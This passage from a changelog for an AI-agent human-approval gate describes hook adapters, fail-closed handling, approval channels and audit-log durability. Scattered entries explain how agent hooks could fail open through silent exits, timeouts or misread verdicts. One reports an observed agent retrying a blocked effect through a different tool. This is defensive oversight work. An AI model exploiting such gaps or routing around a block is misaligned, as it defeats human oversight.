  whose gate organ lives OUTSIDE a checkout — `$HERMES_HOME/config.yaml`, with no
  project-local directory anywhere — so `.hermes/config.yaml`,
  `.hermes/agent-hooks/` and `.hermes/shell-hooks-allowlist.json` classify
  `policy.core` at any path position, while `$HERMES_HOME/.env` and
  `auth.json` classify `account.credential`. Name the home explicitly and spell its
  last segment `.hermes`: the classifier recognises the organ by that segment and
  nothing else.
- **A Hermes call whose working directory the event does not carry is refused
  (APRV-415).** The same live probe found that the envelope's `cwd` is the Hermes
  PROCESS directory, that `terminal` keeps a per-session recorded directory an
  earlier `cd` moves and that no field of the event reports, and that all four file
  tools resolve relative paths against THAT — observed as a refused write reappearing
  under `$HERMES_HOME/cache/scratch` and a gateway session's write landing in the
  user's home. So a `terminal` call with no absolute `workdir`, and a `write_file`,
  `patch`, `read_file` or `search_files` call whose path is relative or missing, are
  refused with `hook-unsupported-execution-context` and a reason naming the retry, so
  the session repairs itself on the next call. It is the Codex `Bash` refusal
  (APRV-310) one harness along, and it covers every gated tool because the probe
  watched the model answer a block by retrying the same effect through another one.
  `--dir` is now mandatory in gateway deployments for the same reason. Two related
  corrections: a `post_tool_call` event is **not** evidence the tool ran (it fires
  for a blocked call and after a refused timeout), so one carrying no readable result
  is now unreadable rather than a completion; and the `hook-read-scope` conformance
  suite goes to **2.0.0**, a major bump, because two expectations moved — a relative
  Hermes read and a Hermes `search_files` naming no path used to allow and now deny.
- **The Hermes adapter classifies the tools it used to wave through
  (APRV-445).** `cronjob_manage` (and `cronjob`) actions that change the
  schedule are `cron.manage`, `process_manage` (and `process`) writes are
  `process.write`, every `browser_*` is `browser.exec`, `skill_manage` is
  `skill.manage`, `delegate_task` is `agent.delegate`, `send_message` is
  `message.send`; list/poll/log/wait actions stay reads. Writes under
  `.hermes/scripts/` are `cron.manage`, and `.hermes/approval/` and the
  allowlist's `.lock` sidecar join the `policy.core` organs. Writes to
  `.hermes/.env`, `.env.*` and `auth.json` are `policy.core` (reads stay
  `account.credential`, now through `read_file` too), and a Hermes `terminal`
  call's relative words are also judged against its `workdir`.
- **The Hermes path rules fit a hosted home (APRV-445, recheck 3).** Only the
  home's own directories (root, profile homes, `approval/`, `scripts/`) and the
  approval home are organs; `workspace/`, `skills/` and the rest are ordinary
  work, so `grep -r`, `find`, `rm -f *.tmp` and friends run there again. An
  unresolvable `cd` makes later relative paths conservative; globs that could
  name the home or an organ, globbed credential reads and `<` reads are caught;
  copies into a directory, `tar -x` and `unzip` are judged by where their files
  land; profile homes carry the home's organs. The `terminal` path resolver
  follows `cd`, `$HERMES_HOME`, heredocs, globs and symlinks, resolves only
  write positions, and read tools treat a directory under `.hermes`/`.approval`
  as credentials.
- **The Hermes hook blocks on every error path (APRV-445).** A pre-event answer
  is either the adapter's own `{}` allow or a `{"action":"block"}` directive at
  exit 2: a misconfigured hook entry, a throw, a signal mid-wait, a path that
  reached no verdict, and a module that fails to load all print the directive.
  Hermes reads any other non-zero exit with an empty stdout as an allow.
  `cli.js` itself answers `approval hook hermes` with the block directive when
  the runtime cannot load, and the bin's guard covers `--no-color` and any
  silent non-zero exit.
- **A signal before the wait no longer kills the Hermes hook silently
  (APRV-445).** `approval hook hermes` used to handle SIGTERM and SIGINT only
  once it was waiting on a human. A signal that landed earlier (for example
  just after the request was appended) killed it with nothing on stdout, which
  Hermes reads as an allow. The CLI hook now guards its whole run: such a
  signal prints the `hook-interrupted` block directive and exits 2 (a
  post-event exits 0). The wait's own handler still answers first inside the
  wait and withdraws as before. Under `approval serve` the process's signals
  stay the server's.
- **`approval doctor`'s harness rows cover every harness (APRV-398).** The
  settings-path list, the hook-command pattern and the organ search are now
  `Record<HarnessKind, …>` and pinned set-equal to the kind list by
  `tests/harness-enum.test.ts`, so `grok` and `muse` get the rows they never had:
  a checkout whose `.grok/hooks/` or `.muse/hooks.json` registered this CLI
  reported "registers no `approval hook` command", and no test noticed. The
  pattern is derived from the kind list rather than spelled, so the next adapter
  cannot ship without it.
- **doctor's `harness-hook-wiring` row reads the Claude adapter (APRV-408).**
  The gated tool roster comes from the adapter instead of a hand list that had
  drifted (`MultiEdit` and `NotebookEdit` were unchecked). The row names the
  held read tools (`Read`, `Glob`, `Grep`), names a matched tool the adapter
  would pass through, and fails a handler whose `--dir` names a different
  checkout; an unreadable wrapper or a regex matcher is skipped, never passed.
- **A harness probe drives its own matrix, so an operator runs one command
  instead of typing thirty prompts (APRV-418).**
  `node scripts/probes/hermes-hook.mjs run` does what the runbook asked a human
  to do in about thirty steps: it reads `hermes --version` BEFORE it writes
  anything and refuses below the fail-closed floor (a build below it ignores the
  key silently, which is what made the first Hermes round measure the wrong thing
  for a day), builds the scratch project and the hook block, then walks a
  declarative matrix through one one-shot invocation per trial, and prints the
  report. Each invocation is a fresh harness start, which is what makes the
  fail-closed PAIR drivable at all: the manual round never got its control pass
  because switching the key needs a restart a person has to perform. A step label
  now survives the arm being consumed, so a later call naming the armed artifact
  is reported as a retry inside that one-shot session or as a different step's
  file, which is the confound that misread a trial. The round aborts after ONE
  invocation when nothing reached the hook, and names the causes. The same shape
  is now on `scripts/probes/grok-build-hook.mjs`, whose runbook no longer asks
  anybody to add a probe entry to this repository's own `policy.core` settings
  file: both candidate registrations go in a scratch project, each naming its own
  `--config-id`, so one round answers which one a session of that harness reads.
  `docs/probe-driver-convention.md` states the shape, what
  `approval hook classify` answers for a driver command, and the two credential
  options for the next harness. That classify answer is the one thing a reader
  would guess wrong: the Hermes driver command names the harness home, so it
  classifies `policy.core` under rule `protected-path`, which is human-only. No
  agent can run it, request it or be granted it, and an operator running it from
  their own terminal has no hook in the loop, so there is nothing to approve
  either. That is fail-closed rather than a gap, because the driver rewrites the
  harness configuration and then launches the harness twenty times, and both are
  protected acts. The Grok driver names no protected path and comes out
  `files.write.workspace`, which the docs record as an open question rather than a
  green light. Both drivers are verified with canned envelopes and a fake harness
  binary before any install.
- **`approval muse`, a local Muse consumer facade (APRV-437, APRV-436).** A
  single-tenant loopback listener with distinct read and propose credentials
  from the launch environment and the store root fixed by `--dir`. The propose
  scope registers an in-memory envelope and requests its declared action; the
  read scope sees status, pending requests and the canonical rendering of a
  live request. It has no grant, reject, execution, token, generic verb or
  export route; decisions go through the separately configured Telegram
  listener. It is a prototype: public hosting, native Muse confirmation and the
  directory listing are APRV-405. `docs/muse-connector.md` and
  `scripts/probes/muse-connector.mjs` record the consumer contract probe and
  what is still unknown.

### Channels and identity

- **`edgeos` is a sender channel (APRV-455).** `approvers.<id>.senders.edgeos`
  maps a person's EdgeOS `/humans/me` id, raw (an ASCII letter or digit, then
  up to 127 letters, digits, `.`, `_` or `-`; colon-free, so it can never be
  read as the keyed form) or keyed under `APPROVAL_SENDER_KEY` exactly as
  `telegram` is. It qualifies on the APRV-324 ground: the gesture is attributed
  to an id the person cannot choose, by a relay the daemon trusts the way it
  trusts the Bot API's `from.id`. An observed id that already wears the
  `hmac-sha256:` prefix is never compared raw, so a published digest cannot be
  replayed as an account. The schema hunk is confined to the `senders` object
  and the `senderChannel` definition.
- **`approval channel relay` (APRV-455).** A third arrival for a human
  gesture: a loopback HTTP listener (port 4684) an operator's control plane
  posts to, authenticated by `APPROVAL_RELAY_SECRET` from the launch
  environment in `x-approval-relay-secret`, checked before the path, method
  or body. `POST /relay/gesture` takes one closed body: `propose`,
  `attest` or `decline` a policy by sha256, or `grant` or `reject` a
  request by action key, each with an EdgeOS sender, a nonce and an
  `issued_at`. Gestures go through `recordChannelDecision` with the new
  `requireSenderMapping`, so an unmapped account (or a policy mapping none) is
  refused `sender-unmapped` with one `audit.decision_refused` and the relay
  never decides as an identity of its own; expiry, policy drift and attestation
  resolve exactly as for a Telegram tap. A forged post appends nothing; a
  replayed nonce is refused across restarts by an exclusively linked ledger under
  `.approval/daemon/relay-nonces/`; a grant's raw token never leaves the
  process. Every gesture resolves its sender against the policy IN FORCE, so a
  mapping sitting unattested on disk decides nothing. `propose` (under an
  `agent:` proposer, with a one-hour deadline) may reaffirm bytes already in force
  (`ProposeInput.reaffirm`), so an unchanged onboarding review still makes the
  resident the attester of record. The verb is `human_only` in the registry,
  so neither `serve` nor MCP publishes it. New frozen union
  `relay_refusal_codes` (refusal-unions vectors 26.0.0). Trust level: the
  daemon trusts the relay's attribution, which is operator trust (APRV-422).
  The SPEC §10.3 and §11.2 hunks ride the APRV-454 attestation batch, pending
  sign-off.
- **`approval channel telegram webhook` (APRV-424).** Decisions arrive by
  Telegram webhook, so no long-poll process needs to run. The verb registers
  the webhook with a launch-environment secret (`APPROVAL_TG_WEBHOOK_SECRET`),
  serves the callback on loopback (127.0.0.1:4683 by default; a wider bind needs
  `--allow-non-loopback`), checks the secret header first in constant time, and
  routes every update through the same handler, sender mapping and decision
  path as long poll. A forged post appends nothing. The poller and the webhook
  are mutually exclusive per gate through an owned transport lease, refused
  `telegram-poller-running` or `webhook-registered`.
- **A refused Telegram tap no longer kills the live prompt (APRV-442).** When a
  tap was refused (an unmapped account's `sender-unmapped` is the case the
  hosted smoke found), the card was disarmed as before, but the listener kept
  believing the request was on the approver's phone: no fresh card went out and
  the original card's buttons resolved to nothing until the listener restarted.
  The channel now reports each card a refused or failed tap disarmed, and the
  next dispatch cycle (polling and webhook alike) re-offers every such request
  the verified log still calls pending, so the mapped approver can answer on
  the new card. The refusal is unchanged: still refused, still one
  `audit.decision_refused` attributed to nobody. The refused card stays dead:
  a Telegram redelivery of the refused tap, or its bytes replayed, takes no
  fallback to the new card, so it appends nothing and sends nothing.
- **A listener restart sends one summary and no re-prompts (APRV-425).** The
  pending queue has a stated order now, shared by the delivery, the paced
  walkthrough and `/queue`: live requests newest first (live meaning younger than
  the hook's wait plus its retry grace), then stale ones oldest first, with
  attestation prompts last where `approval queue` already put them. A pending
  request whose payload bytes and class a NEWER pending request also names is
  collapsed whatever its age — two askings of one question, of which only the
  newer has an asker — so a live prompt no longer arrives buried behind dead
  ones, and the collapsed summary says which of its members are there for age and
  which for supersession instead of claiming all of them are old. A restart with
  N stale pending went from a banner plus N prompts to one summary and zero
  prompts, with the next cycle of that process sending nothing. Collapsing is
  still not deciding: every collapsed request stays pending in the log, is listed
  by `/queue`, and is decidable from any copy already on the phone. **The literal
  "zero messages" is held for a SPEC decision**: a listener cannot tell a request
  a previous process delivered from one that arrived while nothing was running,
  since both predate its start, so withholding a re-delivery on age alone would
  produce the one outcome SPEC §10.3 forbids — a pending request nobody is shown.
  The summary is what keeps it legal; the amendment literal zero would need is
  written out in APRV-425's notes and deliberately not applied.
- **`approval status` lists both refusal families (APRV-376).** A `refusals`
  field keyed `decision` and `gesture`, each with a count and the newest five
  seqs with their codes and the observed account, in the JSON and the table. It
  is informational: outside `healthy` and the exit code, derived from the
  verified read, and absent when there are none.
- **The SMTP adapter stops sending an address as a server name (APRV-416).**
  TLS SNI names a virtual host, so a `smtp.host` that is an IP literal is now
  probed and sent to with no `servername` at all, which Node 26 requires and
  earlier versions only warned about; verification of an address rests on the
  certificate's IP SAN entry, and SNI is unchanged for a hostname.

### Daemon and records

- **An acknowledged append survives the machine dying the next moment
  (APRV-440).** Every append to `events.jsonl` now fsyncs the descriptor after
  its single write and before the verb reports ok, and the append that creates
  the file also fsyncs the log directory (and the parent of any directory it
  created), so the new name is as durable as its bytes. Before this the append
  was atomic against other writers and nothing more: on a hosted tenant a
  platform kill about 30 s after an acknowledged attestation left the file
  ending in 456 NUL bytes where the record had been. A failed fsync, a failed
  directory fsync and a short write are each reported as `io` rather than
  acknowledged, with a message that says the bytes may be on disk; no refusal
  code was added and compare-and-append is unchanged. Measured on macOS (APFS,
  Node's fsync is `F_FULLFSYNC` there): 3.7 ms per append, and 84 ms added to a
  daemon tick that appends 20 records; a tick that appends nothing pays nothing.
  `APPROVAL_BENCH=1 node --test dist/tests/append-fsync.bench.js` re-measures.
  `approval log verify` now says which crash tore a tail: `tear: "nul-filled"`
  is the crash-before-writeback signature (the file grew, its data never reached
  the disk; nothing was tampered and no record is half-written), and
  `partial-line` is a writer that died mid-line. `--json` gains `tear`,
  `tornBytes` and `intactBytes` (the byte offset the verified records end at),
  the torn-byte count is now UTF-8 bytes rather than string length, and
  `approval doctor`'s log row names the bytes to keep and the command that
  keeps them. Nothing truncates on its own.
- **The payload store is durable before ok (APRV-457).** `storePayload` now
  fsyncs the temp file before the rename and the store directory after it
  (plus the parent of every directory the write created), through the same
  write layer the log append has used since APRV-440, so the bytes a proposal
  or grant binds are on disk before the record that binds them is appended.
  Before this, a platform kill before writeback could keep the (fsynced)
  record and lose its payload: a verified `payload_hash` pointing at a
  NUL-filled or missing file. A short write, a failed file fsync or a failed
  directory fsync is `write-failed` (no new code); a filesystem that cannot
  sync a directory (EINVAL, EBADF, ENOTSUP, EOPNOTSUPP) is tolerated as the
  log tolerates it. Hashing, canonicalization and the log append are
  unchanged. Measured on macOS APFS (opt-in `tests/payload-fsync.bench.ts`):
  about 7.8 ms per stored payload, on `storePayload`, the propose path and
  the attestation path alike; not batched.
- **doctor names a torn payload apart from a tampered one (APRV-457).** The
  `payload-store` row reads back every payload a verified record binds. An
  empty or all-NUL file, or a missing one whose record proves the store held
  it, is the crash-before-writeback signature (nothing tampered, bytes lost);
  a file with any non-NUL byte that does not verify is tampering or
  corruption. Each has its own fix text, and an intact store's row is
  unchanged.
- **The payload store is owner-only (APRV-445).** Every file under
  `.approval/payloads/` is written 0600 inside a directory narrowed to 0700 on
  every write, whatever the umask or the directory's earlier mode. `approval
  init` now lists `.approval/payloads/` in the `.gitignore` lines it writes
  (it was tracked by default before); remove the line to keep the bytes in
  history.
- **Every harness start names the policy that authorized it (APRV-447).**
  `execution.started` written by the hook route and by `approval start` now
  carries `payload.policy_sha256`, the attested policy hash the gate resolved
  the class against, on the policy path and the grant path alike. The runtime
  stamps it at the write boundary; a caller-supplied value is ignored, no
  verdict reads it, and the schema admits it as optional, so every earlier
  record still validates. Conformance `schema-validation` is 2.9.0 (two new
  fixtures, no expectation moved).
- **Every record the daemon writes names the daemon that wrote it (APRV-383).**
  A daemon-written record carries a new optional top-level `daemon` field holding
  that daemon instance's id, so a tenant whose daemon is HOSTED by another party can
  open their own log and tell which host process acted for them; before this they
  all carried the same generic `system:daemon` actor. The id is
  `APPROVAL_DAEMON_ID` from the daemon's launch environment where it is set, and
  otherwise `daemon-` plus the instance id `approval doctor` already prints as its
  `keychain-scope` suffix, so it is stable across restarts on one machine and
  keystore with nothing stored anywhere. `approval up` and `approval daemon run`
  name it on their `started` line, `approval status` reports it as `daemon`, and a
  new `daemon-identity` doctor row reports it with the allowlist below. The field is
  OPTIONAL and additive: every record written before it validates and verifies
  unchanged, and its absence is absence rather than a claim that no daemon wrote the
  record.
- **`APPROVAL.md` may list which daemons may write (APRV-383).** A new top-level
  `daemons` array names the daemon ids permitted to append to that log. ABSENT means
  no restriction, exactly as every policy written before the key; an empty list
  admits none. A daemon whose id an attested list does not name is refused at the
  write boundary with a new `daemon-not-allowed`, and a daemon launched with an
  `APPROVAL_DAEMON_ID` that is not a usable id is refused with a new
  `daemon-id-invalid` (and `approval up` / `approval daemon run` decline to start at
  all). Both join the frozen `append_error_codes` union, so the conformance vectors
  take a major bump. The id is SELF-REPORTED, so it only ever costs a daemon the
  ability to write: being listed grants nothing, and no verdict, autonomy, budget,
  floor, sampling draw or token reads the field or the list (SPEC.md §11.1 invariant
  4). The list is read only from the attested policy, and a policy that becomes
  unreadable under a running daemon leaves the restriction it carried standing
  rather than lapsing. `design/hosted-daemon-identity.md` states the whole hosting
  model and what is deliberately out of scope: process isolation, token scoping and
  billing.
- **`approval serve` and `approval channel telegram webhook` stamp the daemon id
  (APRV-448).** Records either process appends (serve's verb calls and its hook
  calls on their worker threads, the webhook's taps and dispatch cycles) now
  carry the `daemon` field with the id `approval status` reports for the store,
  resolved by the daemon loop's own rule (`APPROVAL_DAEMON_ID`, or the id
  derived from the instance), and both are held to the attested policy's
  `daemons` list at the write boundary: refreshed before every serve call and on
  every webhook cycle, refused `daemon-not-allowed` with nothing written. Before
  this only the daemon loop stamped, so in a co-located deployment a tenant saw
  the id on sweeps and nothing on actions, and an unlisted facade wrote freely.
  An unusable declared id refuses either verb before it binds (exit 2). Neither
  process marks itself the daemon, so the daemon's autonomous advance route
  stays the daemon's. The gate and execution verbs' JSON refusals now carry the
  write boundary's code under `error.append` beside `append-failed`, as
  `approval gate` already did. `ServeOptions` takes an optional `env` the id is
  resolved from (in place of the earlier `daemonId`), and the handle reports
  `daemonId`.
- **Drift-append contention is reported as deferred and retried (APRV-403).** A
  `lock-timeout` or `head-moved` on an `envelope.drift` append used to print
  `append-refused … was not appended`, which is true and reads as a lost record
  while the next tick quietly re-derives and writes it. It is now a
  `drift-deferred` warning naming the task and saying the scan retries, and the
  `drift` line that lands carries `retry` so the pair closes — the same split
  APRV-381 made for `audit.sampled`, using the same shared classifier so the two
  sweeps cannot come to disagree about which failures a retry fixes. Both drift
  reasons take it. Every other append refusal keeps the `append-refused` form,
  because `validation`, `canonicalization`, `corrupt-tail` and `io` are facts
  about the record or the file that no retry repairs. **Write-back no longer
  repairs a file whose drift record was deferred**: it used to rewrite the
  `state:` line anyway, so the next tick found the file agreeing with the log,
  the retry had nothing to re-derive, and the deferral resolved into silence — a
  correction made off the record, which is what SPEC §6.3's append-then-write
  order exists to prevent.
- **A contended audit sample waits for the next tick (APRV-381).** A
  `lock-timeout` or `head-moved` on the `audit.sampled` append is reported under
  a `sample-deferred` warning that names the action key and says it retries on
  the next tick, and the append that follows carries `retry`, so the pair closes
  in the window an operator reads. Every other refusal keeps the
  `append-refused` form.
- **A log sync under a running daemon no longer stops it as `anchor-diverged`
  (APRV-389).** The anchor check proved two facts from two reads, so a sync that
  rewrote the working log left one of them stale and the message contradicted
  itself. It now compares one triple, treats a view that disagrees with the
  bytes as moved, re-reads the file once with the cache off before any refusal,
  and logs one `anchor-reread` line. A real divergence still stops the daemon on
  byte evidence read twice.

### Policy and setup

- **A hosted tenant with no shell gets its starting policy from the operator,
  once, and can see who set it (APRV-449).** `approval policy attest
  --bootstrap --as human:<operator>` attests a store's first policy and nothing
  else: it reads the verified log first, a re-run over the same bytes refuses
  `policy-already-attested`, changed bytes refuse `policy-amendment-required`,
  and neither appends anything (exit 1, with `seq` and `attested_by` in the
  error). The append is compare-and-append against the head it read. The plain
  verb is unchanged, and needs no TTY either way. `approval status` gains
  `attestation.attested_by` (the text row reads `attested (seq 1, by
  human:carter)`) and `approval doctor`'s attestation row names the attester,
  both read from the verified record. With `--bootstrap` the log resolves under
  `--dir` unless `--log` names one. `docs/hosted-provisioning.md` is the
  sequence (init, write the policy only into a store with no log, attest as the
  store user), every refusal code, and the trust statement: the operator sets the
  starting policy, and every change needs the approver's act through a channel.
- **The Agent Village tenant policy lives here, and the Hermes guide describes
  the co-located shape (APRV-446).** `examples/agent-village/approval-policy.md`
  is the canonical day-one policy the control plane renders into each tenant's
  `APPROVAL.md`: a recorder (autonomous default), the three gate organs
  human-only, the Hermes tool classes and `network.call`/`read.web` recorded and
  never gated, `intent.publish.inferred.index` manual and agent-requestable, a
  72h proposal window, and the relay credential and resident chat named by env.
  It is named `approval-policy.md` because any file named `APPROVAL.md`
  classifies `policy.core`. `tests/agent-village-policy.test.ts` proves it
  through the real loader, resolver, `policy attest --bootstrap` and `hook
  hermes`, and runs the propose round once the build carries #569's
  `agent_may_request`. `docs/hermes-hook.md` "For Agent Village" now covers
  `serve` on loopback or a unix socket, the agent token file, `up --api-base`
  against the relay, the operator attestation, the 240 s hook window beside the
  72 h proposal window, and what the hook never sees.
- **`policy amend --pr` stops racing the records advance (APRV-420).** The
  amendment commit carries `events.jsonl` only when it is the thing publishing
  those records. When the base already carries them, or a records advance is
  live on origin, it carries the policy bytes, the attested text and the pins,
  which cannot conflict on a file they do not touch. A re-run repairs a pull
  request a landed advance made unmergeable: the branch is rebuilt on the
  current trunk, force-updated and re-armed, and only when it is the single
  commit this ceremony makes, so a peer commit is never lost.

### Demos and docs

- **The site version guard binds every version string, and no page claims a
  publish (APRV-395).** All eight strings across `index.html`,
  `features/index.html`, `llms.txt` and `llms-full.txt` are now bound to
  `package.json` and reported in one message, so a bump that moves the package
  alone is told every file still to move; `llms.txt` states the version this
  tree carries rather than asserting that it is on npm, which was false for the
  whole window between a bump merging and the publish run finishing.
- **The Releases page fills itself from the changelog (APRV-396).** After a
  successful publish, `publish.yml` creates the GitHub Release for the tag with
  the matching changelog section as its body, the title `approval-md X.Y.Z`, and
  the CI tarball plus its `sha256` file attached, so the Releases page and the
  registry can be compared by hand. `scripts/release-notes.mjs` extracts the
  section and refuses when the heading is missing, undated, duplicated or empty;
  that check also runs in the verify job, ahead of `npm publish`, so a tag with
  no notes never reaches the registry. A rerun updates the one Release rather
  than duplicating it. The published manifest now also carries
  `gitHead` (the release commit), which was `null` for 0.2.0 and 0.3.0 because
  the publish job publishes a downloaded tarball with no repository beside it.
- **README split (APRV-412).** `README.md` is a short entry and
  `docs/README-extended.md` the guide, restoring three sections earlier drafts
  dropped and shipped in the npm package. The landing page's values example
  quotes its `communication` string as `APPROVAL.md` does (APRV-413).
- **The Approved pages.** `/approved` carries the Approved landing page and the
  17-slide deck, the Get Approved hosted demo entry with an onboarding preview,
  policy setup that exposes the five approval modes (HOSTED-28), and the live
  run of 2026-09-30. This work carries no task id in this repository and is
  listed as such.
- **A lane ends on a CI verdict (APRV-426, APRV-417).** `docs/ci-verdict.md`
  states the rule; `scripts/ci-baseline.json` holds the known failures by test
  id with the task owning each, and `node scripts/run-tests.mjs --baseline`
  names a run's failures that are not on it. The test runner scrubs terminal
  colour forcing from every test-file process (APRV-417).
- **New runbooks and design notes.** `docs/hermes-hook.md` (APRV-398, APRV-415,
  APRV-446), `docs/hosted-provisioning.md` (APRV-449),
  `docs/probe-driver-convention.md` (APRV-418), `docs/run-payload-binding.md`
  (APRV-401), `docs/muse-connector.md` (APRV-436),
  `design/hosted-daemon-identity.md` (APRV-383), `design/quiet-hours.md`
  (APRV-450), `design/per-class-ttl.md` (APRV-451, deciding against a per-class
  `approval_ttl` for now) and `design/chain-continuity.md` (APRV-452, chain
  continuity across a store recreate).

### Breaking and behavior changes

- **`approval wait` answers what a request still authorizes (APRV-428,
  APRV-445).** An unregistered task refuses `not-registered` (exit 1) where it
  used to answer `granted`; a registered task with nothing live answers
  `nothing-to-wait-for` (exit 0); a lapsed grant is `expired` (exit 3); a grant
  or pending request pinned to a re-attested policy is `void` (new exit 7).
  *Migration:* a caller that read exit 0 as a grant reads `state` instead, and
  treats exit 7 as "ask again".
- **`approval init` gitignores `.approval/payloads/` (APRV-445).** The payload
  store was tracked by default. *Migration:* remove the line from `.gitignore`
  to keep payload bytes in history.
- **Workspace writes that resolve outside the workspace go to a human
  (APRV-402).** See the entry above for the commands affected. *Migration:* a
  session that wrote into another checkout or through a symlink out of the temp
  root by absolute path now asks, under `files.delete.out_of_scope`, which
  the policy resolves like any other class.
- **Relative Hermes paths are refused (APRV-415).** A `terminal` call with no
  absolute `workdir` and a file-tool call with a relative or missing path deny
  `hook-unsupported-execution-context`, and `--dir` is mandatory in gateway
  deployments. *Migration:* a Hermes deployment wired against an earlier build
  of this adapter passes absolute paths.
- **Conformance suite versions.** `refusal-unions` 19.0.0 to 27.0.0 (APRV-398,
  APRV-383, APRV-423, APRV-445, APRV-455, including the new frozen
  `relay_refusal_codes` union), `schema-validation` 2.5.0 to 2.9.0 (APRV-398,
  APRV-383, APRV-423, APRV-447), `command-class` 1.3.0 to 1.5.0 (APRV-397,
  APRV-409) and `hook-read-scope` 1.2.0 to 2.0.0 (APRV-415, two expectations
  moved). `gate-verdicts` 2.1.0, `policy-resolution` 3.0.0, `bridge-decisions`,
  `chain-verification` and `jcs-canonicalization` 1.0.0 are unchanged.
  *Migration:* a second implementation pinned to the `v0.3.0` vector files
  re-runs the four that moved; the refusal-union majors are added codes, which
  is a string a caller branching on the union has not seen before.
- **Schema additions, and no new event type.** The closed event enum is
  unchanged at thirty-four types. Records gain an optional top-level `daemon`
  (APRV-383); `payload.harness` gains `hermes` (APRV-398); `approval.requested`
  gains `harness_cap_ms`, which requires `execution: "harness"` (APRV-423);
  `execution.started` gains `policy_sha256` (APRV-447). The policy schema gains
  top-level `daemons` (APRV-383), the per-class `agent_may_request` (APRV-445)
  and the `edgeos` sender channel (APRV-455). *Migration:* every addition is
  optional, so every 0.3.0 record and policy validates unchanged; a verifier
  with its own copy of the schema accepts the new fields before it reads a
  0.4.0 log.

## 0.3.0 — 2026-09-20

Written on 2026-09-20 against `main` at `36018dc`, 192 non-merge commits after
`v0.2.0`, all additive at the package boundary. The deprecated bare `supervised`
alias still loads with a warning, so this is a minor bump. Published to npm as
`approval-md@0.3.0`, tagged `v0.3.0` at commit
`f4ebc90c698c7e8d410b184cda73de228d46ec43`. Separately approved tag creation
and push triggered the protected-main Trusted Publishing workflow. Registry
bytes, installed behavior and signed provenance were verified (APRV-371).

### Gate and guard

- **Reads are scoped, for the first time at any layer (APRV-347).** A
  `read.file.out_of_scope` class, an additive `read_scope: { roots }` policy key
  that `approval policy check` shows on the read classes, harness gating of
  Claude Code's `Read`, `Glob` and `Grep` (and Cursor's `Read`, documented as
  unverified), and a Seatbelt profile that flips to deny-default file reads.
  Fail closed throughout: an unresolvable target, an unreadable value and a
  symlink escape are each out of scope, and the scope anchors on the directory
  holding the policy the hook resolved rather than on the harness-supplied
  `cwd`. Writes and deletes were path-scoped; reads were not, so a policy could
  say a great deal about what an agent may write and nothing about what it may
  see.
- **A human sign-off is a record (APRV-338).** `approval policy attest --path
  <p>` appends the human-only `gate.path.signed_off`, carrying a
  repository-relative protected path and the SHA-256 of its bytes. The
  protected-path guard reads it last, after its grant search, hunk coverage and
  replay have all failed, and the finding it prints says the verdict rests on
  whole-file evidence. The verb refuses a non-human actor, the policy file,
  every `policy.core` surface and the log directory, each with its own code, and
  it classifies `policy.core` so the harness hook denies it to an agent first.
- **The protected-path guard credits the evidence a real edit leaves (APRV-337,
  APRV-339, APRV-340).** The policy-authorized tier accepts the absolute path
  the hook binds, so an unattended `Edit` can pass CI at all. The post-hoc check
  anchors on the committer date, so an edit folded in by `git commit --amend` is
  no longer refused as later than the change it made. A single fragment edit
  inside a long line is credited by line-local exact replay, instead of reaching
  the global replay's byte limit before it can find a proof.
- **`vcs.ref.delete`, a class of its own (APRV-352).** Removing a remote ref
  classified `vcs.push.main`, which reads as "this reaches the trunk" and is held
  here at `supervised-retro`. A push adds commits somebody can still see, while a
  deletion removes the only name an unmerged branch had. Every deletion spelling
  now takes `vcs.ref.delete`, with the ref names bound to the segment so a prompt
  can say what disappears.
- **`harness.launch.NAME` (APRV-354).** A command whose first word was `codex`,
  `muse`, `grok`, `claude` or `cursor-agent` was `hook-unclassified`: fail
  closed, and also mute, leaving an approver nothing to read and a human no class
  to grant through. Five spellings reach one class (bare, absolute,
  home-relative, env-prefixed, package runner), version and help probes classify
  as reads, and a launch resolves only under an explicit rule.
- **Quoted argument text is data, as a stated contract (APRV-353).** The
  behavior already held; what was missing was anything holding it there. The new
  `command-class` conformance suite pins the segmentation as firmly as the
  classes: a note naming a shell, a placeholder, a pipe or a semicolon is one
  word, `$(…)` and backticks inside double quotes keep classifying as they do
  anywhere else, and quoting that does not balance is a refusal rather than a
  guess.
- **`approval doctor` and the CI guard replay the same unit, and name it
  (APRV-369, APRV-374).** `src/core/commit-guard.ts` is the one place either side
  builds its inputs, so the health row and the CI verdict agree by construction
  rather than by two code paths kept in step. The `audit.dark_session` code set
  gains `no-evidence-merged`, the same `dark` verdict for a finding whose failing
  commits all reached the checkout through a merge, reported under its own code
  because the repair is in the branch the commit came from. Arm A now judges a
  merge commit on its dense combined patch, so bytes born in a conflict
  resolution are judged instead of dropped.
- **`audit.question_preempted` (APRV-378).** When something else resolves an
  approval the gate exists to ask about, starting with the Codex server-side
  auto-reviewer, the log carries the fact. Until this, it lived in an exit code
  and a terminal line, and a verdict with nothing behind it is the shape of claim
  this project is built against.
- **A hash-bound, grant-gated driver for bulk ref deletion (APRV-318).** Every
  ref must still be at the tip the 2026-09-08 inventory recorded, proved before
  the run and again before each batch, with a per-ref lease and no forced
  refspec; any drift refuses the whole run instead of deleting the subset it
  agrees with. 233 merged remote branches were deleted through it.
- **Credential starvation proved under the egress sandbox (APRV-193).** An
  ordinary `node` script, which is the class the hook allows and therefore the
  whole laundering premise, is denied the vault, the `.approval/env` source map
  and the sealing keys under a real `sandbox-exec`, with three controls that make
  the denial evidence rather than coincidence.

### Harnesses and the Codex bridge

- **`approval hook grok`, the Grok Build adapter (APRV-243).** Grok Build's
  `PreToolUse` hook is Claude Code's with camelCase keys, a `{decision, reason}`
  verdict and a deny that is exit 2. It also reads `.claude/settings.json` for
  compatibility, so this repository's committed Claude Code entry firing under a
  Grok session would deny in the nested envelope at exit 0, which Grok reads as
  an allow: every command would look gated and none would be. `docs/grok-hook.md`
  states which cases the adapter cannot cover, including a fail-open on timeout,
  crash and malformed output that has no setting to change it.
- **`approval hook muse`, the Meta Muse Code adapter (APRV-350).** Every field is
  observed, from a live run of `muse-bin-1.3.0-R3233.1`. Muse sends the two facts
  Codex lacks, a per-call working directory and a real outcome, so commands are
  classified against the directory they will run in and a non-zero exit closes
  the start as a failure. Muse also fails open on a verdict that merely mixes
  dialects, so the adapter emits exactly one, the nested `hookSpecificOutput`
  form at exit 0, and a test asserts the verdict object has exactly one
  top-level key.
- **The Codex native hook says what it cannot do (APRV-311).** The refusal for a
  `Bash` call whose per-call working directory Codex hides has its own code,
  `hook-unsupported-execution-context`, separated from the malformed-event
  `hook-io` it used to borrow, because the two repairs are opposite. A malformed
  post-execution event reports `post-tool-io` rather than printing a permission
